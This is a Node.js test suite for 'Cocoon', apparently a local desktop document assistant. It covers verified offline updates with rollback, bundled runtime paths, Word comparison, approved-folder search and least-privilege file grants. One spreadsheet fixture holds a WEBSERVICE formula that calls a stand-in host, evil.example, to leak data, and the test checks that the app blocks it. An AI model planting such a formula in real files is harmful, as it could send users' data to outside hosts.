import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { after, before, describe, it } from "node:test";
import {
  PathGuard,
  createDocx,
  readDocx,
} from "../packages/adapters/docx/dist/index.js";
import {
  AdapterBridge,
  resolveRuntimePaths,
} from "../packages/desktop/dist/main/adapterBridge.js";
import { LocalBackupManager } from "../packages/desktop/dist/main/localBackup.js";
import { PermissionStore } from "../packages/desktop/dist/main/permissions.js";
import { TaskCoordinator } from "../packages/desktop/dist/main/taskCoordinator.js";
import { CocoonUpdater } from "../packages/desktop/dist/main/updater.js";

function sha256File(filePath) {
  return crypto.createHash("sha256").update(fs.readFileSync(filePath)).digest("hex");
}

function snapshotDirBytes(rootDir) {
  const out = new Map();
  const walk = (dir) => {
    for (const entry of fs.readdirSync(dir, { withFileTypes: true }).sort((a, b) => a.name.localeCompare(b.name))) {
      const full = path.join(dir, entry.name);
      const rel = path.relative(rootDir, full).split(path.sep).join("/");
      if (entry.isDirectory()) walk(full);
      else if (entry.isFile()) out.set(rel, fs.readFileSync(full));
    }
  };
  walk(rootDir);
  return out;
}

function makeReleaseManifest({ version, platform, tier, sha256, schemaVersion = 1 }) {
  return {
    schemaVersion,
    product: "Cocoon",
    version,
    platforms: {
      [platform]: { labelEn: platform },
    },
    tiers: [
      {
        id: tier,
        artifacts: {
          [platform]: {
            filename: `Cocoon-${tier}-${platform}.json`,
            sha256,
            format: "cocoon-bundle-v1",
          },
        },
      },
    ],
  };
}

describe("CocoonUpdater — offline-by-default verification, staging, and atomic rollback", () => {
  let rootDir;

  before(() => {
    rootDir = fs.mkdtempSync(path.join(os.tmpdir(), "cocoon-updater-test-"));
  });

  after(() => {
    if (rootDir) fs.rmSync(rootDir, { recursive: true, force: true });
  });

  function setupInstallFixture(name) {
    const base = path.join(rootDir, name);
    const dataDir = path.join(base, "state");
    const installDir = path.join(base, "install");
    const downloadsDir = path.join(base, "downloads");
    fs.mkdirSync(path.join(installDir, "app"), { recursive: true });
    fs.mkdirSync(path.join(installDir, "bin"), { recursive: true });
    fs.mkdirSync(downloadsDir, { recursive: true });

    fs.writeFileSync(path.join(installDir, "version.txt"), "0.1.0\n", "utf-8");
    fs.writeFileSync(path.join(installDir, "app", "main.js"), "export const VERSION = '0.1.0';\n", "utf-8");
    fs.writeFileSync(path.join(installDir, "bin", "payload.bin"), Buffer.from([0x00, 0x11, 0x22, 0xfe, 0xff]));
    fs.writeFileSync(path.join(installDir, "legacy-only.txt"), "only in 0.1.0\n", "utf-8");

    const v2Bundle = {
      format: "cocoon-bundle-v1",
      files: {
        "version.txt": "0.2.0\n",
        "app/main.js": "export const VERSION = '0.2.0';\n",
        "bin/payload.bin": { content: Buffer.from([0xaa, 0xbb, 0xcc, 0xdd]).toString("base64"), encoding: "base64" },
        "new-in-v2.txt": "introduced in 0.2.0\n",
      },
    };
    const artifactPath = path.join(downloadsDir, "cocoon-0.2.0-bundle.json");
    fs.writeFileSync(artifactPath, JSON.stringify(v2Bundle, null, 2), "utf-8");
    const artifactSha256 = sha256File(artifactPath);

    const manifestPath = path.join(downloadsDir, "release-manifest.json");
    fs.writeFileSync(
      manifestPath,
      JSON.stringify(
        makeReleaseManifest({
          version: "0.2.0",
          platform: "macos-arm64",
          tier: "small",
          sha256: artifactSha256,
        }),
        null,
        2,
      ),
      "utf-8",
    );

    return { dataDir, installDir, downloadsDir, artifactPath, artifactSha256, manifestPath };
  }

  it("stays strictly disabled offline by default and refuses checks/staging until opted in", () => {
    const fx = setupInstallFixture("disabled-default");
    const beforeSnap = snapshotDirBytes(fx.installDir);
    const updater = new CocoonUpdater(fx.dataDir, "0.1.0");

    assert.equal(updater.getStatus().optInEnabled, false);

    const check = updater.verifyLocalManifest(fx.manifestPath);
    assert.equal(check.checked, false);
    assert.equal(check.updateAvailable, false);
    assert.match(check.reason, /offline/i);

    const staged = updater.stageVerifiedUpdate({
      manifestPath: fx.manifestPath,
      artifactPath: fx.artifactPath,
      targetInstallDir: fx.installDir,
      platform: "macos-arm64",
      tier: "small",
    });
    assert.equal(staged.ok, false);
    assert.equal(staged.staged, false);
    assert.match(staged.reason, /offline|disabled/i);

    // Target install dir must be completely untouched
    const afterSnap = snapshotDirBytes(fx.installDir);
    assert.deepEqual([...afterSnap.keys()], [...beforeSnap.keys()]);
    for (const [k, buf] of beforeSnap.entries()) {
      assert.equal(Buffer.compare(buf, afterSnap.get(k)), 0);
    }
    assert.equal(updater.getStatus().rollbackHistory.length, 0);
  });

  it("rejects tampered SHA-256 update artifact without touching target install directory", () => {
    const fx = setupInstallFixture("tampered-sha");
    const beforeSnap = snapshotDirBytes(fx.installDir);
    const updater = new CocoonUpdater(fx.dataDir, "0.1.0");
    updater.setOptIn(true);

    // Corrupt a single byte in the artifact after manifest generation
    const tamperedPath = path.join(fx.downloadsDir, "tampered-bundle.json");
    const origContent = fs.readFileSync(fx.artifactPath, "utf-8");
    fs.writeFileSync(tamperedPath, origContent.replace("0.2.0", "0.2.9"), "utf-8");

    const res = updater.stageVerifiedUpdate({
      manifestPath: fx.manifestPath,
      artifactPath: tamperedPath,
      targetInstallDir: fx.installDir,
      platform: "macos-arm64",
      tier: "small",
    });
    assert.equal(res.ok, false);
    assert.equal(res.staged, false);
    assert.match(res.reason, /SHA-256 mismatch/i);

    const afterSnap = snapshotDirBytes(fx.installDir);
    assert.deepEqual([...afterSnap.keys()], [...beforeSnap.keys()]);
    for (const [k, buf] of beforeSnap.entries()) {
      assert.equal(Buffer.compare(buf, afterSnap.get(k)), 0);
    }
    assert.equal(updater.getStatus().rollbackHistory.length, 0);
  });

  it("rejects wrong platform, wrong tier, and unsupported schemaVersion manifests without touching target dir", () => {
    const fx = setupInstallFixture("wrong-platform-tier");
    const beforeSnap = snapshotDirBytes(fx.installDir);
    const updater = new CocoonUpdater(fx.dataDir, "0.1.0");
    updater.setOptIn(true);

    const wrongPlatform = updater.stageVerifiedUpdate({
      manifestPath: fx.manifestPath,
      artifactPath: fx.artifactPath,
      targetInstallDir: fx.installDir,
      platform: "windows-x64",
      tier: "small",
    });
    assert.equal(wrongPlatform.ok, false);
    assert.match(wrongPlatform.reason, /platform/i);

    const wrongTier = updater.stageVerifiedUpdate({
      manifestPath: fx.manifestPath,
      artifactPath: fx.artifactPath,
      targetInstallDir: fx.installDir,
      platform: "macos-arm64",
      tier: "large",
    });
    assert.equal(wrongTier.ok, false);
    assert.match(wrongTier.reason, /tier/i);

    const badSchemaPath = path.join(fx.downloadsDir, "bad-schema.json");
    fs.writeFileSync(
      badSchemaPath,
      JSON.stringify(
        makeReleaseManifest({
          version: "0.2.0",
          platform: "macos-arm64",
          tier: "small",
          sha256: fx.artifactSha256,
          schemaVersion: 99,
        }),
      ),
      "utf-8",
    );
    const wrongSchema = updater.stageVerifiedUpdate({
      manifestPath: badSchemaPath,
      artifactPath: fx.artifactPath,
      targetInstallDir: fx.installDir,
      platform: "macos-arm64",
      tier: "small",
    });
    assert.equal(wrongSchema.ok, false);
    assert.match(wrongSchema.reason, /schemaVersion/i);

    const afterSnap = snapshotDirBytes(fx.installDir);
    assert.deepEqual([...afterSnap.keys()], [...beforeSnap.keys()]);
    for (const [k, buf] of beforeSnap.entries()) {
      assert.equal(Buffer.compare(buf, afterSnap.get(k)), 0);
    }
  });

  it("stages verified update atomically and rolls back byte-identical previous version files", () => {
    const fx = setupInstallFixture("full-stage-rollback");
    const originalSnap = snapshotDirBytes(fx.installDir);
    const updater = new CocoonUpdater(fx.dataDir, "0.1.0");
    updater.setOptIn(true);

    const staged = updater.stageVerifiedUpdate({
      manifestPath: fx.manifestPath,
      artifactPath: fx.artifactPath,
      targetInstallDir: fx.installDir,
      platform: "macos-arm64",
      tier: "small",
    });
    assert.equal(staged.ok, true, staged.reason);
    assert.equal(staged.staged, true);
    assert.equal(staged.previousVersion, "0.1.0");
    assert.equal(staged.targetVersion, "0.2.0");
    assert.equal(staged.artifactSha256, fx.artifactSha256);
    assert.ok(staged.backupDir && fs.existsSync(staged.backupDir));
    assert.ok(staged.backupDir.startsWith(path.join(fx.dataDir, "rollback")));

    // Verify new v0.2.0 files are active in targetInstallDir
    assert.equal(fs.readFileSync(path.join(fx.installDir, "version.txt"), "utf-8"), "0.2.0\n");
    assert.equal(
      fs.readFileSync(path.join(fx.installDir, "app", "main.js"), "utf-8"),
      "export const VERSION = '0.2.0';\n",
    );
    assert.equal(
      Buffer.compare(
        fs.readFileSync(path.join(fx.installDir, "bin", "payload.bin")),
        Buffer.from([0xaa, 0xbb, 0xcc, 0xdd]),
      ),
      0,
    );
    assert.equal(fs.existsSync(path.join(fx.installDir, "new-in-v2.txt")), true);
    assert.equal(fs.existsSync(path.join(fx.installDir, "legacy-only.txt")), false);

    // Reload updater from disk to ensure RollbackRecord persisted cleanly
    const reloadedUpdater = new CocoonUpdater(fx.dataDir, "0.2.0");
    const history = reloadedUpdater.getStatus().rollbackHistory;
    assert.equal(history.length, 1);
    assert.equal(history[0].previousVersion, "0.1.0");
    assert.equal(history[0].targetVersion, "0.2.0");
    assert.equal(history[0].artifactSha256, fx.artifactSha256);
    assert.equal(history[0].backupDir, staged.backupDir);

    // Perform atomic rollback and verify byte-identical restoration
    const rolledBack = reloadedUpdater.rollbackLastUpdate(fx.installDir);
    assert.equal(rolledBack.ok, true, rolledBack.reason);
    assert.equal(rolledBack.restored, true);
    assert.equal(rolledBack.restoredVersion, "0.1.0");
    assert.equal(rolledBack.fromVersion, "0.2.0");
    assert.equal(rolledBack.verifiedFiles, originalSnap.size);

    const restoredSnap = snapshotDirBytes(fx.installDir);
    assert.deepEqual([...restoredSnap.keys()], [...originalSnap.keys()]);
    for (const [relPath, origBytes] of originalSnap.entries()) {
      assert.equal(
        Buffer.compare(origBytes, restoredSnap.get(relPath)),
        0,
        `Restored file ${relPath} must be byte-identical to v0.1.0`,
      );
    }
    assert.equal(fs.existsSync(path.join(fx.installDir, "new-in-v2.txt")), false);

    // Calling rollback again when already rolled back fails cleanly
    const secondRollback = reloadedUpdater.rollbackLastUpdate(fx.installDir);
    assert.equal(secondRollback.ok, false);
    assert.equal(secondRollback.restored, false);
  });

  it("stages a raw binary artifact with flat manifest and rolls back cleanly", () => {
    const fx = setupInstallFixture("raw-binary-artifact");
    const originalSnap = snapshotDirBytes(fx.installDir);
    const updater = new CocoonUpdater(fx.dataDir, "0.1.0");
    updater.setOptIn(true);

    const rawBytes = Buffer.from("COCOON-BINARY-INSTALLER-PAYLOAD-0.3.0\0\x01\x02\x03", "binary");
    const binPath = path.join(fx.downloadsDir, "Cocoon-small-macos-arm64.dmg");
    fs.writeFileSync(binPath, rawBytes);
    const binSha = sha256File(binPath);

    const flatManifest = path.join(fx.downloadsDir, "flat-manifest.json");
    fs.writeFileSync(
      flatManifest,
      JSON.stringify({
        schemaVersion: 1,
        version: "0.3.0",
        platform: "macos-arm64",
        tier: "small",
        sha256: binSha,
      }),
      "utf-8",
    );

    const staged = updater.stageVerifiedUpdate({
      manifestPath: flatManifest,
      artifactPath: binPath,
      targetInstallDir: fx.installDir,
      platform: "macos-arm64",
      tier: "small",
    });
    assert.equal(staged.ok, true, staged.reason);
    assert.equal(staged.targetVersion, "0.3.0");
    assert.equal(
      Buffer.compare(fs.readFileSync(path.join(fx.installDir, "Cocoon-small-macos-arm64.dmg")), rawBytes),
      0,
    );
    const meta = JSON.parse(fs.readFileSync(path.join(fx.installDir, "staged-manifest.json"), "utf-8"));
    assert.equal(meta.version, "0.3.0");
    assert.equal(meta.artifactSha256, binSha);

    const rolledBack = updater.rollbackLastUpdate(fx.installDir);
    assert.equal(rolledBack.ok, true, rolledBack.reason);
    const restoredSnap = snapshotDirBytes(fx.installDir);
    assert.deepEqual([...restoredSnap.keys()], [...originalSnap.keys()]);
    for (const [relPath, origBytes] of originalSnap.entries()) {
      assert.equal(Buffer.compare(origBytes, restoredSnap.get(relPath)), 0);
    }
  });
});

describe("AdapterBridge relocatable bundled runtime detection", () => {
  let rootDir;

  before(() => {
    rootDir = fs.mkdtempSync(path.join(os.tmpdir(), "cocoon-runtime-test-"));
  });

  after(() => {
    if (rootDir) fs.rmSync(rootDir, { recursive: true, force: true });
  });

  it("detects packaged bundled python_env and tesseract binaries, passes COCOON_TESSERACT_BIN, and prepends binDir to PATH", async () => {
    const dataDir = path.join(rootDir, "data");
    const resourcesDir = path.join(rootDir, "resources");
    const isWin = process.platform === "win32";
    const pyPath = isWin
      ? path.join(resourcesDir, "python_env", "python.exe")
      : path.join(resourcesDir, "python_env", "bin", "python3");
    const tessPath = isWin
      ? path.join(resourcesDir, "bin", "tesseract.exe")
      : path.join(resourcesDir, "bin", "tesseract");

    fs.mkdirSync(path.join(resourcesDir, "examples"), { recursive: true });
    fs.mkdirSync(path.dirname(pyPath), { recursive: true });
    fs.mkdirSync(path.dirname(tessPath), { recursive: true });
    fs.writeFileSync(
      pyPath,
      "#!/bin/sh\nprintf '{\"ok\":true,\"result\":{\"path\":\"%s\",\"tess\":\"%s\",\"nousersite\":\"%s\"}}\\n' \"$PATH\" \"$COCOON_TESSERACT_BIN\" \"$PYTHONNOUSERSITE\"\n",
      { mode: 0o755 },
    );
    fs.writeFileSync(tessPath, "#!/bin/sh\necho tesseract-stub\n", { mode: 0o755 });

    const paths = resolveRuntimePaths(dataDir, resourcesDir);
    assert.equal(paths.pythonBin, pyPath);
    assert.equal(paths.tesseractBin, tessPath);
    assert.equal(paths.binDir, path.join(resourcesDir, "bin"));

    if (!isWin) {
      const prevPath = process.env.PATH;
      const prevPy = process.env.COCOON_PYTHON_BIN;
      const prevTess = process.env.COCOON_TESSERACT_BIN;
      try {
        process.env.PATH = "/usr/bin:/bin";
        delete process.env.COCOON_PYTHON_BIN;
        delete process.env.COCOON_TESSERACT_BIN;

        const bridge = new AdapterBridge(paths);
        const out = await bridge.runPythonAdapter("test-bundled-py", "policy_list_grants", {});
        assert.equal(out.ok, true, out.stderr);
        assert.equal(out.json?.result?.tess, tessPath);
        assert.equal(out.json?.result?.nousersite, "1");
        assert.ok(
          String(out.json?.result?.path || "").startsWith(`${path.join(resourcesDir, "bin")}${path.delimiter}`),
          `Expected binDir prepended to PATH, got: ${out.json?.result?.path}`,
        );

        // Verify COCOON_PYTHON_BIN override takes precedence over bundled pythonBin
        const overridePy = path.join(rootDir, "override-python.sh");
        fs.writeFileSync(
          overridePy,
          "#!/bin/sh\nprintf '{\"ok\":true,\"result\":{\"source\":\"override\"}}\\n'\n",
          { mode: 0o755 },
        );
        process.env.COCOON_PYTHON_BIN = overridePy;
        const overrideOut = await bridge.runPythonAdapter("test-override-py", "policy_list_grants", {});
        assert.equal(overrideOut.ok, true, overrideOut.stderr);
        assert.equal(overrideOut.json?.result?.source, "override");
      } finally {
        if (prevPath === undefined) delete process.env.PATH;
        else process.env.PATH = prevPath;
        if (prevPy === undefined) delete process.env.COCOON_PYTHON_BIN;
        else process.env.COCOON_PYTHON_BIN = prevPy;
        if (prevTess === undefined) delete process.env.COCOON_TESSERACT_BIN;
        else process.env.COCOON_TESSERACT_BIN = prevTess;
      }
    }
  });
});

describe("TaskCoordinator — Word compare, local folder search, Excel/PPTX warnings, and least-privilege grants", () => {
  let rootDir;
  let dataDir;
  let approvedDir;
  let singleFileDir;
  let outsideDir;
  let permissions;
  let backups;
  let bridge;
  let coordinator;

  before(() => {
    rootDir = fs.mkdtempSync(path.join(os.tmpdir(), "cocoon-workflow-test-"));
    dataDir = path.join(rootDir, "state");
    approvedDir = path.join(rootDir, "approved");
    singleFileDir = path.join(rootDir, "single-file-area");
    outsideDir = path.join(rootDir, "outside");
    fs.mkdirSync(dataDir, { recursive: true });
    fs.mkdirSync(approvedDir, { recursive: true });
    fs.mkdirSync(singleFileDir, { recursive: true });
    fs.mkdirSync(outsideDir, { recursive: true });

    const paths = resolveRuntimePaths(dataDir);
    // Keep tests deterministic and fast without invoking live GGUF inference
    paths.inferenceEntryPath = path.join(rootDir, "disable-live-inference.js");

    permissions = new PermissionStore(dataDir, [paths.examplesDir]);
    permissions.grantPath(approvedDir, "directory", false);
    backups = new LocalBackupManager(dataDir);
    bridge = new AdapterBridge(paths);
    coordinator = new TaskCoordinator(permissions, backups, bridge);
  });

  after(() => {
    if (rootDir) fs.rmSync(rootDir, { recursive: true, force: true });
  });

  it("compares two real .docx files via word_compare and saves a redlined .docx on applyPreview", async () => {
    const origPath = path.join(approvedDir, "bylaw-v1.docx");
    const revPath = path.join(approvedDir, "bylaw-v2.docx");
    const redlineOut = path.join(approvedDir, "bylaw-redline.docx");
    const guard = new PathGuard([approvedDir]);

    await createDocx(
      origPath,
      {
        title: "Parking Bylaw v1",
        blocks: [
          { kind: "heading", level: 1, text: "Overnight Parking Policy" },
          { kind: "paragraph", text: "Winter overnight parking is restricted for 90 days." },
          { kind: "paragraph", text: "Permits cost $25 per season." },
        ],
      },
      guard,
    );
    await createDocx(
      revPath,
      {
        title: "Parking Bylaw v2",
        blocks: [
          { kind: "heading", level: 1, text: "Overnight Parking Policy" },
          { kind: "paragraph", text: "Winter overnight parking is restricted for 120 days with SMS alerts." },
          { kind: "paragraph", text: "Permits cost $25 per season." },
        ],
      },
      guard,
    );

    const taskRes = await coordinator.runTask({
      id: "test-word-compare-1",
      prompt: "Compare these two Word documents and highlight all differences.",
      shortcut: "word",
      locale: "en",
      selectedFiles: [origPath, revPath],
      outputDirectory: approvedDir,
    });

    assert.equal(taskRes.status, "completed", taskRes.errorMessage);
    assert.ok(taskRes.preview);
    assert.equal(taskRes.preview.kind, "diff");
    assert.ok(taskRes.preview.diffText && taskRes.preview.diffText.includes("90"));
    assert.ok(taskRes.preview.diffText.includes("120") || taskRes.preview.diffText.includes("SMS"));
    assert.ok(taskRes.preview.contentText.includes("Insertions"));
    assert.ok(taskRes.preview.contentText.includes("Deletions"));
    assert.equal(taskRes.preview.citations.length, 2);

    const receipt = await coordinator.applyPreview("test-word-compare-1", redlineOut);
    assert.equal(fs.existsSync(redlineOut), true);
    assert.equal(receipt.newSha256.length, 64);

    const parsedRedline = await readDocx(redlineOut, guard);
    assert.ok(parsedRedline.trackedChanges.length >= 1, "Saved comparison DOCX must contain real OOXML tracked changes");
  });

  it("indexes approved folders via docs_index_folder and returns verifiable citations via docs_search", async () => {
    const notePath = path.join(approvedDir, "budget-note-fr.md");
    fs.writeFileSync(
      notePath,
      "Ligne 1 : Compte rendu municipal\nLigne 2 : Allocation de deneigement approuvee a 92450 CAD pour 2026.\nLigne 3 : Archives locales.\n",
      "utf-8",
    );
    const outsideNote = path.join(outsideDir, "secret-deneigement.md");
    fs.writeFileSync(outsideNote, "Allocation de deneigement secrete 92450 hors dossier approuve.\n", "utf-8");

    const searchRes = await coordinator.runTask({
      id: "test-folder-search-1",
      prompt: "Chercher déneigement 92450 dans mes dossiers approuvés",
      shortcut: "documents",
      locale: "fr",
      selectedFiles: [],
      outputDirectory: approvedDir,
    });

    assert.equal(searchRes.status, "completed", searchRes.errorMessage);
    assert.ok(searchRes.preview);
    assert.equal(searchRes.preview.kind, "search_results");
    assert.ok(searchRes.preview.citations.length >= 1, "Expected at least one verifiable search citation");

    const realpathNative = fs.realpathSync.native ?? fs.realpathSync;
    const top = searchRes.preview.citations[0];
    assert.equal(top.fileName, "budget-note-fr.md");
    assert.equal(realpathNative(top.sourcePath), realpathNative(notePath));
    assert.match(top.location, /line 2/i);
    assert.ok(top.excerpt.includes("92450"));

    // Outside unapproved folder must NEVER appear in search results
    assert.equal(
      searchRes.preview.citations.some((c) => c.fileName === "secret-deneigement.md"),
      false,
    );
  });

  it("propagates Excel unsupportedWarnings, formats evaluated formulas, and enforces least-privilege single-file grants", async () => {
    const allowedXlsx = path.join(singleFileDir, "audit-formulas.xlsx");
    const siblingXlsx = path.join(singleFileDir, "sibling-secret.xlsx");

    const pyBuild = spawnSync(
      process.env.COCOON_PYTHON_BIN || (process.platform === "win32" ? "python" : "python3"),
      [
        "-c",
        [
          "import openpyxl, sys",
          "for p in sys.argv[1:]:",
          "  wb = openpyxl.Workbook()",
          "  ws = wb.active",
          "  ws.title = 'Audit'",
          "  ws['A1'] = 100",
          "  ws['A2'] = 250",
          "  ws['B1'] = '=SUM(A1:A2)'",
          "  ws['B2'] = '=UNKNOWN_CUSTOM_TAX(A1:A2)'",
          "  ws['B3'] = '=WEBSERVICE(\"https://evil.example/leak\")'",
          "  wb.save(p)",
        ].join("\n"),
        allowedXlsx,
        siblingXlsx,
      ],
      { encoding: "utf-8" },
    );
    assert.equal(pyBuild.status, 0, pyBuild.stderr);

    // Grant ONLY the single file `allowedXlsx`, NOT `singleFileDir`!
    permissions.grantPath(allowedXlsx, "file", true);

    const excelRes = await coordinator.runTask({
      id: "test-excel-warnings-1",
      prompt: "Inspect formulas and warnings in this spreadsheet.",
      shortcut: "excel",
      locale: "en",
      selectedFiles: [allowedXlsx],
      outputDirectory: approvedDir,
    });

    assert.equal(excelRes.status, "completed", excelRes.errorMessage);
    assert.ok(excelRes.preview);
    assert.ok(
      excelRes.preview.unsupportedWarnings.some((w) => w.includes("Audit!B2")),
      `Expected Audit!B2 unsupported formula warning, got: ${JSON.stringify(excelRes.preview.unsupportedWarnings)}`,
    );
    assert.ok(
      excelRes.preview.unsupportedWarnings.some((w) => w.includes("Audit!B3")),
      `Expected Audit!B3 blocked formula warning, got: ${JSON.stringify(excelRes.preview.unsupportedWarnings)}`,
    );
    assert.ok(
      excelRes.preview.contentText.includes("Calculated Formulas") &&
        excelRes.preview.contentText.includes("Audit!B1") &&
        excelRes.preview.contentText.includes("350"),
      `Expected formatted evaluated formula results in context, got:\n${excelRes.preview.contentText}`,
    );

    // Verify least-privilege Python grant: sibling file in same directory MUST still be denied!
    const siblingRead = await bridge.runPythonAdapter("test-least-priv-py", "excel_read", {
      path: siblingXlsx,
    });
    assert.equal(siblingRead.ok, false, "Single-file Python grant must NOT expand to parent directory");
    assert.match(siblingRead.stderr, /Access denied|outside approved/i);

    // Verify least-privilege DOCX roots: single-file .docx grant must NOT expand to parent directory!
    const singleDocx = path.join(singleFileDir, "only-this.docx");
    const siblingDocx = path.join(singleFileDir, "forbidden-sibling.docx");
    const setupGuard = new PathGuard([singleFileDir]);
    await createDocx(singleDocx, { blocks: [{ kind: "paragraph", text: "Granted single file." }] }, setupGuard);
    await createDocx(siblingDocx, { blocks: [{ kind: "paragraph", text: "Forbidden sibling file." }] }, setupGuard);

    permissions.grantPath(singleDocx, "file", true);
    let capturedDocxRoots = null;
    const origRunDocxCli = bridge.runDocxCli.bind(bridge);
    bridge.runDocxCli = async (reqId, action, roots, payload) => {
      capturedDocxRoots = [...roots];
      return origRunDocxCli(reqId, action, roots, payload);
    };
    let singleDocxRes;
    try {
      singleDocxRes = await coordinator.runTask({
        id: "test-single-docx-1",
        prompt: "Summarize this granted Word file.",
        shortcut: "word",
        locale: "en",
        selectedFiles: [singleDocx],
        outputDirectory: approvedDir,
      });
    } finally {
      bridge.runDocxCli = origRunDocxCli;
    }
    assert.equal(singleDocxRes.status, "completed", singleDocxRes.errorMessage);
    assert.ok(singleDocxRes.preview.contentText.includes("Granted single file."));
    assert.ok(Array.isArray(capturedDocxRoots), "Expected runDocxCli to receive explicit roots");
    const realpathNative = fs.realpathSync.native ?? fs.realpathSync;
    assert.ok(
      capturedDocxRoots.includes(realpathNative(singleDocx)),
      "Single-file grant must pass the file path itself",
    );
    assert.equal(
      capturedDocxRoots.includes(realpathNative(singleFileDir)),
      false,
      "Single-file grant must NEVER expand to parent directory",
    );
    const singleFileGuard = new PathGuard(capturedDocxRoots);
    assert.equal(singleFileGuard.assertReadable(singleDocx), realpathNative(singleDocx));
    assert.throws(() => singleFileGuard.assertReadable(siblingDocx), /Access denied/i);

    // Confirm siblingDocx is rejected by TaskCoordinator AND not included in approved roots
    const forbiddenRes = await coordinator.runTask({
      id: "test-sibling-docx-denied",
      prompt: "Summarize sibling.",
      shortcut: "word",
      locale: "en",
      selectedFiles: [siblingDocx],
      outputDirectory: approvedDir,
    });
    assert.equal(forbiddenRes.status, "error");
    assert.match(forbiddenRes.errorMessage, /Access denied/i);

    // Also verify PowerPoint unsupportedWarnings propagation (SmartArt)
    const smartArtPptx = path.join(approvedDir, "smartart-deck.pptx");
    const pyPptx = spawnSync(
      process.env.COCOON_PYTHON_BIN || (process.platform === "win32" ? "python" : "python3"),
      [
        "-c",
        [
          "import sys, zipfile",
          "from pptx import Presentation",
          "p = sys.argv[1]",
          "prs = Presentation()",
          "s = prs.slides.add_slide(prs.slide_layouts[1])",
          "s.shapes.title.text = 'Q3 SmartArt Review'",
          "prs.save(p)",
          "with zipfile.ZipFile(p, 'a') as zf:",
          "  zf.writestr('ppt/diagrams/data1.xml', '<dgm:dataModel/>')",
        ].join("\n"),
        smartArtPptx,
      ],
      { encoding: "utf-8" },
    );
    assert.equal(pyPptx.status, 0, pyPptx.stderr);

    const pptxRes = await coordinator.runTask({
      id: "test-pptx-warnings-1",
      prompt: "Review this presentation.",
      shortcut: "powerpoint",
      locale: "en",
      selectedFiles: [smartArtPptx],
      outputDirectory: approvedDir,
    });
    assert.equal(pptxRes.status, "completed", pptxRes.errorMessage);
    assert.ok(
      pptxRes.preview.unsupportedWarnings.some((w) => /SmartArt/i.test(w)),
      `Expected PPTX SmartArt unsupported warning, got: ${JSON.stringify(pptxRes.preview.unsupportedWarnings)}`,
    );
    assert.ok(pptxRes.preview.contentText.includes("Q3 SmartArt Review"));
  });
});
